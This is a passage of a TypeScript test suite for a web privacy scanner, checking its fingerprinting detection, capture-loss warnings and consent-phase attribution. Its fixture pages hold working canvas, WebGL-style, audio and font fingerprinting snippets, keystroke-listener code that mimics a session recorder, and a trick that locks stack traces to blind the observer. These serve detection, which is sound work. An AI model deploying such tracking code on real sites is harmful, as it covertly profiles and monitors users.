    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html><title>saturated listener stack</title>
      <input id="field"><canvas id="c" width="64" height="32"></canvas><canvas id="g" width="32" height="32"></canvas>
      <script src="/wrapper.js"></script>
      <script src="http://recorder.example.net/recorder.js"></script>
      <script>setTimeout(() => window.probeThenRegister(), 0)</script>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  // The observe-mode banner read keeps the consent detector out of the
  // default state the r2 builder rejects, as in the shadow-emission test.
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";

  try {
    const visit = await scanSiteWithMeasurement(
      {
        url: "http://saturated.example.com/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );
    const { result, measurement: staged } = visit;

    // The retained evidence publishes.
    assert.deepEqual(
      (result.fingerprintDetections ?? []).map((detection) => detection.kind),
      ["canvas-fingerprinting", "webgl-fingerprinting"]
    );
    for (const api of ["canvas.toDataURL", "webgl.getParameter.UNMASKED_RENDERER_WEBGL", "webgl.readPixels"]) {
      assert.equal(
        result.fingerprintEvents.some((event) => event.api === api && event.count >= 1),
        true,
        `${api} must survive the saturated registration`
      );
    }
    // The listener claim stays censored, on every channel the reader uses:
    // the detector status, the capture-loss ledger, and the v1 warning. Every
    // frame was read, so the v1 line is the listener one, never the frame one.
    assert.deepEqual(staged.measurement.detectors["fingerprint-heuristics"], {
      version: "fingerprint-observer@16",
      status: "partial",
      reason: "scan-failed",
      phaseId: 0
    });
    assert.deepEqual(
      staged.measurement.qualityFacts.captureLoss.filter((loss) => loss.detail === "fingerprint-observer"),
      [{ family: "fingerprinting", phaseId: 0, kind: "dropped", count: 1, detail: "fingerprint-observer" }]
    );
    assert.equal(result.warnings.includes(FINGERPRINT_LISTENER_ATTRIBUTION_LOSS_WARNING), true);
    assert.equal(
      result.warnings.includes(FINGERPRINT_OBSERVER_CAPTURE_LOSS_WARNING),
      false,
      "a frame that was read must not be disclosed as unreadable"
    );

    // Population invariant: the corpus admits a run's fingerprintEvents only
    // when facts.claims["fingerprint-apis"].benchmarkAllowed holds, so this
    // run stays out of that population exactly as it did when the frame was
    // nulled, on the r2 wire and on the v1 wire.
    const r2 = toPublicScanReportR2(
      buildRuntimeScanReportV2R2(visit, "public-api", {
        SITE_BEHAVIOR_LAB_BUILD_COMMIT: "a".repeat(40)
      } as NodeJS.ProcessEnv)
    );
    const r2View = viewFromV2(r2, 2);
    const r2Facts = buildReportFacts(r2View).display;
    assert.deepEqual(
      r2View.runs[0].evidence.fingerprintDetections.map((detection) => detection.kind).sort(),
      ["canvas-fingerprinting", "webgl-fingerprinting"]
    );
    assert.equal(r2Facts.claims["fingerprint-apis"].benchmarkAllowed, false);
    assert.equal(r2Facts.claims["fingerprint-apis"].exactCountAllowed, false);
    assert.deepEqual([...r2Facts.claims["fingerprint-apis"].blockers].sort(), ["detector-incomplete", "family-censored"]);
    assert.equal(r2Facts.claims["session-recording-input-monitoring"].allowed, false);
    // The admitted listener line survives the public r2 boundary verbatim.
    assert.equal(r2View.runs[0].warnings.includes(FINGERPRINT_LISTENER_ATTRIBUTION_LOSS_WARNING), true);
    const v1Facts = buildReportFacts(viewFromV1Report(result)).display;
    assert.equal(v1Facts.claims["fingerprint-apis"].benchmarkAllowed, false);
    assert.deepEqual(v1Facts.claims["fingerprint-apis"].blockers, ["family-censored"]);
  } finally {
    if (previousConsentVerification === undefined) {
      delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    } else {
      process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    }
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a passive read with bounded listener attribution cannot credit a later recorder to the consent phase", { timeout: 30_000 }, async () => {
  // Every passive frame is readable, but the saturated registration withheld
  // the passive listener summaries. If that read counted as a complete
  // passive boundary, the reloaded post-consent document's input monitoring
  // would be missing from it and would be published as starting after the
  // click. The passive boundary stays incomplete instead.
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    if (host === "recorder.example.net") {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end(
        request.url === "/direct.js"
          ? 'const field = document.querySelector("#field");' +
              '["input","keydown","change","paste"].forEach(type => field.addEventListener(type, () => undefined));'
          : PROBE_THEN_REGISTER_SCRIPT
      );
      return;
    }
    if (request.url === "/wrapper.js") {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end(SATURATING_WRAPPER_SCRIPT);
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    const consented = (request.headers.cookie ?? "").includes("cmp-choice=granted");
    response.end(
      consented
        ? `<!doctype html><title>post-consent recorder</title><input id="field">
          <script src="http://recorder.example.net/direct.js"></script>`
        : `<!doctype html><title>passive saturated listener</title>
          <div id="onetrust-banner-sdk">
            <button id="onetrust-accept-btn-handler"
              onclick="document.cookie='cmp-choice=granted; path=/'; location.reload();">
              Accept all
            </button>
          </div>
          <input id="field"><canvas id="c" width="64" height="32"></canvas><canvas id="g" width="32" height="32"></canvas>
          <script src="/wrapper.js"></script>
          <script src="http://recorder.example.net/recorder.js"></script>
          <script>setTimeout(() => window.probeThenRegister(), 0)</script>`
    );
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { measurement: staged } = await scanSiteWithMeasurement(
      {
        url: "http://fingerprint-saturated-phase.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "accept-all"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    const consentPhase = staged.measurement.phases.find((phase) => phase.kind === "consent-interaction");
    assert.ok(consentPhase);
    assert.equal(
      staged.measurement.qualityFacts.captureLoss.some(
        (loss) =>
          loss.family === "fingerprinting" &&
          loss.phaseId === 0 &&
          loss.kind === "dropped" &&
          loss.detail === "fingerprint-observer"
      ),
      true,
      "the bounded passive read is recorded as passive capture loss"
    );
    assert.equal(
      staged.evidence.fingerprintDetections.some((detection) => detection.phaseId === consentPhase.phaseId),
      false,
      "no fingerprint detection may be credited to the consent phase"
    );
    assert.deepEqual(staged.measurement.detectors["fingerprint-heuristics"], {
      version: "fingerprint-observer@16",
      status: "partial",
      reason: "scan-failed",
      phaseId: consentPhase.phaseId
    });
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

// A third-party recommendation widget as Taboola's ellipsis code behaves on
// augusta.com, nwfdailynews.com, wdam.com and abc10.com: it fits headlines by
// measuring every character and adjacent pair in the widget's fonts, several
// hundred distinct one- and two-character strings, while the page beside it
// reads canvas text back and renders an OfflineAudioContext.
const WIDGET_LAYOUT_SCRIPT =
  "window.renderWidget = async function renderWidget() {" +
  '  const probe = document.querySelector("#c");' +
  '  probe.getContext("2d").fillText("Cwm fjordbank glyphs vext quiz", 2, 20);' +
  "  probe.toDataURL();" +
  "  const audio = new OfflineAudioContext(1, 4410, 44100);" +
  "  const oscillator = audio.createOscillator();" +
  "  const compressor = audio.createDynamicsCompressor();" +
  "  oscillator.connect(compressor); compressor.connect(audio.destination); oscillator.start(0);" +
  "  await audio.startRendering();" +
  "  window.renderLayout();" +
  "};" +
  "window.renderLayout = function renderLayout() {" +
  '  const layout = document.createElement("canvas").getContext("2d");' +
  "  const headlines = [" +
  '    "Recommended For You: 71 Things Nobody Tells You About Retirement (And What To Do Now)",' +
  '    "Doctors Stunned: Local Man\'s Quick Trick To Fix Joint Pain Without Pills",' +
  '    "The Best Hotels In Every State, Ranked By Travelers Who Stayed In 2026",' +
  '    "Why Thousands Of Homeowners Are Switching Their Insurance This Week"' +
  "  ];" +
  '  for (const font of ["bold 20px widget-poppins", "bold 16px arial, helvetica, sans-serif", "600 16px montserrat, sans-serif", "bold 18px arial, helvetica, sans-serif"]) {' +
  "    layout.font = font;" +
  "    for (const headline of headlines) for (let index = 0; index < headline.length; index += 1) {" +
  "      layout.measureText(headline[index]); layout.measureText(headline.slice(index, index + 2));" +
  "    }" +
  "  }" +
  "};";

test("a widget's headline layout publishes the frame's canvas and audio evidence and censors the family", { timeout: 30_000 }, async () => {
  // fingerprint-observer@6 nulled this frame at the 129th distinct measured
  // string, so the report published no fingerprint event and no detection
  // for a page that read canvas text back and rendered offline audio. Only
  // the font-measurement summary is now unknown, and that is what stays
  // censored, as capture loss with a partial detector.
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    if (host === "widget.example.net") {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end(WIDGET_LAYOUT_SCRIPT);
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html><title>widget headline layout</title>
      <canvas id="c" width="240" height="110"></canvas>
      <script src="http://widget.example.net/loader.js"></script>
      <script>setTimeout(() => window.renderWidget(), 0)</script>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";

  try {
    const visit = await scanSiteWithMeasurement(
      {
        url: "http://widget-layout.example.com/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );
    const { result, measurement: staged } = visit;

    // The retained evidence publishes; the font heuristic is withheld, never
    // published from Taboola-shaped layout calls.
    assert.deepEqual(
      (result.fingerprintDetections ?? []).map((detection) => detection.kind),
      ["audio-fingerprinting", "canvas-fingerprinting"]
    );
    for (const api of ["canvas.toDataURL", "canvas.measureText", "audio.OfflineAudioContext.startRendering"]) {
      assert.equal(
        result.fingerprintEvents.some((event) => event.api === api && event.count >= 1),
        true,
        `${api} must survive the bounded measurement`
      );
    }
    assert.ok((result.fingerprintEvents.find((event) => event.api === "canvas.measureText")?.count ?? 0) > 128);
    assert.deepEqual(staged.measurement.detectors["fingerprint-heuristics"], {
      version: DETECTOR_VERSIONS["fingerprint-heuristics"],
      status: "partial",
      reason: "scan-failed",
      phaseId: 0
    });
    assert.deepEqual(
      staged.measurement.qualityFacts.captureLoss.filter((loss) => loss.detail === "fingerprint-observer"),
      [{ family: "fingerprinting", phaseId: 0, kind: "dropped", count: 1, detail: "fingerprint-observer" }]
    );
    // Every frame was read, so the v1 line is the font-measurement one,
    // never the frame line, and no other fingerprint line is claimed.
    assert.equal(result.warnings.includes(FINGERPRINT_CANVAS_FONT_EVIDENCE_BOUNDED_WARNING), true);
    for (const line of [
      FINGERPRINT_OBSERVER_CAPTURE_LOSS_WARNING,
      FINGERPRINT_LISTENER_ATTRIBUTION_LOSS_WARNING,
      FINGERPRINT_CANVAS_EVIDENCE_BOUNDED_WARNING
    ]) {
      assert.equal(result.warnings.includes(line), false, line);
    }

    // Population invariant: this run stays out of the fingerprintEvents
    // population on both wires, exactly as it did when the frame was nulled.
    const r2 = toPublicScanReportR2(
      buildRuntimeScanReportV2R2(visit, "public-api", {
        SITE_BEHAVIOR_LAB_BUILD_COMMIT: "a".repeat(40)
      } as NodeJS.ProcessEnv)
    );
    const r2View = viewFromV2(r2, 2);
    const r2Facts = buildReportFacts(r2View).display;
    assert.deepEqual(
      r2View.runs[0].evidence.fingerprintDetections.map((detection) => detection.kind).sort(),
      ["audio-fingerprinting", "canvas-fingerprinting"]
    );
    assert.equal(r2Facts.claims["fingerprint-apis"].benchmarkAllowed, false);
    assert.equal(r2Facts.claims["fingerprint-apis"].exactCountAllowed, false);
    assert.deepEqual([...r2Facts.claims["fingerprint-apis"].blockers].sort(), ["detector-incomplete", "family-censored"]);
    // The admitted line survives the public r2 boundary verbatim.
    assert.equal(r2View.runs[0].warnings.includes(FINGERPRINT_CANVAS_FONT_EVIDENCE_BOUNDED_WARNING), true);
    const v1Facts = buildReportFacts(viewFromV1Report(result)).display;
    assert.equal(v1Facts.claims["fingerprint-apis"].benchmarkAllowed, false);
    assert.deepEqual(v1Facts.claims["fingerprint-apis"].blockers, ["family-censored"]);
  } finally {
    if (previousConsentVerification === undefined) {
      delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    } else {
      process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    }
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

// Two observe-mode visits against the loopback, each frame's evidence set by
// a fixture, for the v1 lines and the capture-loss count in combination.
async function scanFingerprintFixture(
  hostname: string,
  respond: (host: string, url: string, response: import("node:http").ServerResponse) => void
) {
  const upstream = createServer((request, response) => {
    respond(request.headers.host?.split(":")[0] ?? "", request.url ?? "/", response);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    return await scanSiteWithMeasurement(
      { url: `http://${hostname}/`, device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );
  } finally {
    if (previousConsentVerification === undefined) {
      delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    } else {
      process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    }
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
}

test("a frame bounded for listener attribution and font measurement carries both lines and counts once", { timeout: 30_000 }, async () => {
  const { result, measurement: staged } = await scanFingerprintFixture("two-causes.example.com", (host, url, response) => {
    if (host === "recorder.example.net" || host === "widget.example.net") {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end(host === "recorder.example.net" ? PROBE_THEN_REGISTER_SCRIPT : WIDGET_LAYOUT_SCRIPT);
      return;
    }
    if (url === "/wrapper.js") {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end(SATURATING_WRAPPER_SCRIPT);
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html><title>two causes in one frame</title>
      <input id="field"><canvas id="c" width="64" height="32"></canvas><canvas id="g" width="32" height="32"></canvas>
      <script src="/wrapper.js"></script>
      <script src="http://recorder.example.net/recorder.js"></script>
      <script src="http://widget.example.net/loader.js"></script>
      <script>setTimeout(() => { window.probeThenRegister(); window.renderLayout(); }, 0)</script>`);
  });
  // One frame, read, with two summaries withheld: both lines say what was
  // lost, the frame line is not claimed, and the frame counts once.
  assert.equal(result.warnings.includes(FINGERPRINT_LISTENER_ATTRIBUTION_LOSS_WARNING), true);
  assert.equal(result.warnings.includes(FINGERPRINT_CANVAS_FONT_EVIDENCE_BOUNDED_WARNING), true);
  assert.equal(result.warnings.includes(FINGERPRINT_OBSERVER_CAPTURE_LOSS_WARNING), false);
  assert.equal(result.warnings.includes(FINGERPRINT_CANVAS_EVIDENCE_BOUNDED_WARNING), false);
  assert.deepEqual(
    staged.measurement.qualityFacts.captureLoss.filter((loss) => loss.detail === "fingerprint-observer"),
    [{ family: "fingerprinting", phaseId: 0, kind: "dropped", count: 1, detail: "fingerprint-observer" }]
  );
  assert.deepEqual(
    (result.fingerprintDetections ?? []).map((detection) => detection.kind),
    ["canvas-fingerprinting", "webgl-fingerprinting"]
  );
  assert.equal(staged.measurement.detectors["fingerprint-heuristics"].status, "partial");
});

test("an unreadable frame beside a font-bounded frame keeps the frame line alone and counts both", { timeout: 30_000 }, async () => {
  const { result, measurement: staged } = await scanFingerprintFixture("frame-and-bound.example.com", (host, _url, response) => {
    if (host === "widget.example.net") {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end(WIDGET_LAYOUT_SCRIPT);
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    if (host === "tamper.example.net") {
      // A stack the observer cannot trust is an integrity exit: this frame
      // stays unreadable, as before.
      response.end(`<!doctype html><title>locked stack</title><script>
        try { Object.defineProperty(Error, "prepareStackTrace", { configurable: false, writable: false, value: () => "" }); } catch (error) {}
        setTimeout(() => { for (const type of ["keydown", "input", "mousemove", "click"]) document.addEventListener(type, () => undefined); }, 20);
      </script>`);
      return;
    }
    response.end(`<!doctype html><title>unreadable frame beside a bounded one</title>
      <canvas id="c" width="240" height="110"></canvas>
      <iframe src="http://tamper.example.net/frame"></iframe>
      <script src="http://widget.example.net/loader.js"></script>
      <script>setTimeout(() => window.renderWidget(), 0)</script>`);
  });
  // The frame line already covers the withheld summary beside it; the
  // font-measurement line would say every frame was read.
  assert.equal(result.warnings.includes(FINGERPRINT_OBSERVER_CAPTURE_LOSS_WARNING), true);
  for (const line of [
    FINGERPRINT_CANVAS_FONT_EVIDENCE_BOUNDED_WARNING,
    FINGERPRINT_CANVAS_EVIDENCE_BOUNDED_WARNING,
    FINGERPRINT_LISTENER_ATTRIBUTION_LOSS_WARNING
  ]) {
    assert.equal(result.warnings.includes(line), false, line);
  }
  // One unreadable frame and one summary-withheld frame.
  assert.deepEqual(
    staged.measurement.qualityFacts.captureLoss.filter((loss) => loss.detail === "fingerprint-observer"),
    [{ family: "fingerprinting", phaseId: 0, kind: "dropped", count: 2, detail: "fingerprint-observer" }]
  );
  assert.deepEqual(
    (result.fingerprintDetections ?? []).map((detection) => detection.kind),
    ["audio-fingerprinting", "canvas-fingerprinting"]
  );
  assert.equal(staged.measurement.detectors["fingerprint-heuristics"].status, "partial");
});

test("a passive read with a bounded font measurement cannot credit a later font probe to the consent phase", { timeout: 30_000 }, async () => {
  // Every passive frame is readable, but the widget's layout overflowed the
  // measured-string bound, so the passive read withheld its canvas-font
  // summary. If that read counted as a complete passive boundary, the
  // reloaded post-consent document's font probe would be missing from it and
  // would be published as starting after the click. The boundary stays
  // incomplete instead.
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    if (host === "widget.example.net") {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end(
        request.url === "/probe.js"
          ? 'const probe = document.createElement("canvas").getContext("2d");' +
              'for (const font of ["12px probe-a", "12px probe-b", "12px probe-c", "12px probe-d"]) {' +
              '  probe.font = font; probe.measureText("mmmmmmmmmmlli"); probe.measureText("mmmmmmmmmmlli");' +
              "}"
          : WIDGET_LAYOUT_SCRIPT
      );
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    const consented = (request.headers.cookie ?? "").includes("cmp-choice=granted");
    response.end(
      consented
        ? `<!doctype html><title>post-consent font probe</title>
          <script src="http://widget.example.net/probe.js"></script>`
        : `<!doctype html><title>passive widget layout</title>
          <div id="onetrust-banner-sdk">
            <button id="onetrust-accept-btn-handler"
              onclick="document.cookie='cmp-choice=granted; path=/'; location.reload();">
              Accept all
            </button>
          </div>
          <script src="http://widget.example.net/loader.js"></script>
          <script>setTimeout(() => window.renderLayout(), 0)</script>`
    );
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { measurement: staged } = await scanSiteWithMeasurement(
      {
        url: "http://fingerprint-font-bounded-phase.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "accept-all"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    const consentPhase = staged.measurement.phases.find((phase) => phase.kind === "consent-interaction");
    assert.ok(consentPhase);
    assert.equal(
      staged.measurement.qualityFacts.captureLoss.some(
        (loss) =>
          loss.family === "fingerprinting" &&
          loss.phaseId === 0 &&
          loss.kind === "dropped" &&
          loss.detail === "fingerprint-observer"
      ),
      true,
      "the bounded passive read is recorded as passive capture loss"
    );
    assert.equal(
      staged.evidence.fingerprintDetections.some((detection) => detection.phaseId === consentPhase.phaseId),
      false,
      "no fingerprint detection may be credited to the consent phase"
    );
    assert.deepEqual(staged.measurement.detectors["fingerprint-heuristics"], {
      version: DETECTOR_VERSIONS["fingerprint-heuristics"],
      status: "partial",
      reason: "scan-failed",
      phaseId: consentPhase.phaseId
    });
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("malformed upstream status metadata becomes explicit request capture loss", { timeout: 20_000 }, async () => {
  const upstream = createNetServer((socket) => {
    let request = "";
    socket.on("data", (chunk) => {
      request += chunk.toString("latin1");
      if (!request.includes("\r\n\r\n")) return;
      socket.removeAllListeners("data");
      const path = request.split(" ")[1] ?? "/";
      if (path === "/bad.js") {
        socket.end(Buffer.from("HTTP/1.1 200 Bad\x07Phrase\r\nContent-Length: 0\r\nConnection: close\r\n\r\n", "latin1"));
        return;
      }
      const body = "<!doctype html><title>Malformed subresource fixture</title><script src='/bad.js'></script>";
      socket.end(
        `HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: ${Buffer.byteLength(body)}\r\nConnection: close\r\n\r\n${body}`
      );
    });
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      { url: "http://malformed-scan.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );
    assert.equal(result.summary.pageTitle, "", "page-authored titles are withheld by redaction policy");
    assert.equal(result.summary.status, 200, "the malformed subresource does not fail the recorded visit");
    assert.equal(
      result.warnings.includes(INVALID_UPSTREAM_RESPONSE_WARNING),
      true
    );
    assert.equal(
      staged!.measurement.qualityFacts.captureLoss.some(
        (loss) => loss.family === "requests" && loss.phaseId === null && loss.kind === "dropped" && loss.count >= 1
      ),
      true
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("an ordinary upstream subresource failure does not censor request evidence", { timeout: 20_000 }, async () => {
  let failedSubresourceHits = 0;
  const upstream = createNetServer((socket) => {
    let request = "";
    socket.on("data", (chunk) => {
      request += chunk.toString("latin1");
      if (!request.includes("\r\n\r\n")) return;
      socket.removeAllListeners("data");
      const path = request.split(" ")[1] ?? "/";
      if (path === "/unavailable.js") {
        failedSubresourceHits += 1;
        socket.destroy();
        return;
      }
      const body = "<!doctype html><title>Ordinary failure fixture</title><script src='/unavailable.js'></script>";
      socket.end(
        `HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: ${Buffer.byteLength(body)}\r\nConnection: close\r\n\r\n${body}`
      );
    });
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      { url: "http://ordinary-failure.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );
    assert.equal(failedSubresourceHits, 1);
    assert.equal(result.summary.pageTitle, "", "page-authored titles are withheld by redaction policy");
    assert.equal(result.summary.status, 200, "the ordinary subresource failure does not fail the recorded visit");
    assert.equal(result.warnings.includes(INVALID_UPSTREAM_RESPONSE_WARNING), false);
    // The counterpart to the partial-coverage disclosure: a run whose observer
    // read every frame must NOT carry the hedge, or the hedge stops meaning
    // anything and every clean report reads as degraded.
    assert.equal(
      result.warnings.includes(FINGERPRINT_OBSERVER_CAPTURE_LOSS_WARNING),
      false,
      "complete fingerprint frame coverage must not be disclosed as a capture loss"
    );
    assert.equal(
      result.warnings.includes(FINGERPRINT_LISTENER_ATTRIBUTION_LOSS_WARNING),
      false,
      "complete listener attribution must not be disclosed as a capture loss"
    );
    assert.equal(
      staged!.measurement.qualityFacts.captureLoss.some(
        (loss) => loss.detail === "fingerprint-observer"
      ),
      false
    );
    assert.equal(
      staged!.measurement.qualityFacts.captureLoss.some(
        (loss) => loss.family === "requests" && loss.phaseId === null && loss.kind === "dropped"
      ),
      false
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("excluded privacy-policy traffic cannot censor the main visit's request evidence", { timeout: 20_000 }, async () => {
  const upstreamPaths: string[] = [];
  const upstream = createNetServer((socket) => {
    let request = "";
    socket.on("data", (chunk) => {
      request += chunk.toString("latin1");
      if (!request.includes("\r\n\r\n")) return;
      socket.removeAllListeners("data");
      const path = request.split(" ")[1] ?? "/";
      upstreamPaths.push(path);
      if (path === "/bad.js") {
        socket.end(Buffer.from("HTTP/1.1 200 Bad\x07Phrase\r\nContent-Length: 0\r\nConnection: close\r\n\r\n", "latin1"));
        return;
      }
      if (path === "/policy-worker.js") {
        const workerBody = "postMessage('policy-only')";
        socket.end(
          `HTTP/1.1 200 OK\r\nContent-Type: application/javascript\r\nContent-Length: ${Buffer.byteLength(workerBody)}\r\nConnection: close\r\n\r\n${workerBody}`
        );
        return;
      }
      if (path === "/experiment.js") {
        const scriptBody = "globalThis.experimentLoaded = true";
        socket.end(
          `HTTP/1.1 200 OK\r\nContent-Type: application/javascript\r\nContent-Length: ${Buffer.byteLength(scriptBody)}\r\nConnection: close\r\n\r\n${scriptBody}`
        );
        return;
      }
      const policyText =
        "We collect information and use cookies for analytics and advertising. ".repeat(12);
      const body = path === "/privacy"
        ? `<!doctype html><title>Privacy</title><h1>Privacy Policy</h1><p>${policyText}</p><script>new Worker('/policy-worker.js')</script><script src='/bad.js'></script>`
        : "<!doctype html><title>Main</title><a href='/privacy'>Privacy Policy</a><script src='http://optimizely.com/experiment.js'></script>";
      socket.end(
        `HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: ${Buffer.byteLength(body)}\r\nConnection: close\r\n\r\n${body}`
      );
    });
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      { url: "http://policy-main.test/", device: "desktop", gpcEnabled: true, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    assert.equal(upstreamPaths[0], "/");
    assert.equal(upstreamPaths.includes("/privacy"), true);
    assert.equal(upstreamPaths.includes("/bad.js"), true);
    assert.equal(upstreamPaths.includes("/policy-worker.js"), true);
    assert.equal(upstreamPaths.includes("/experiment.js"), true);
    assert.equal(result.requests.length, 2, "the policy visit stays outside the public request log");
    assert.deepEqual(
      result.domains
        .filter((domain) => domain.tracker?.entity === "Optimizely")
        .map((domain) => domain.tracker?.category),
      ["experimentation"],
      "the main visit keeps the catalogued but unclassified service"
    );
    assert.deepEqual(result.privacyPolicy?.mentionedEntities, []);
    assert.deepEqual(result.privacyPolicy?.unmentionedEntities, []);
    assert.equal(result.warnings.includes(INVALID_UPSTREAM_RESPONSE_WARNING), false);
    assert.equal(result.warnings.includes(GPC_WORKER_CAPTURE_LOSS_WARNING), false);
    assert.equal(
      staged!.measurement.qualityFacts.captureLoss.some(
        (loss) => loss.family === "requests" && loss.phaseId === null && loss.kind === "dropped"
      ),
      false
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a direct PDF privacy policy completes through the bounded scan proxy", { timeout: 30_000 }, async () => {
  const policyText =
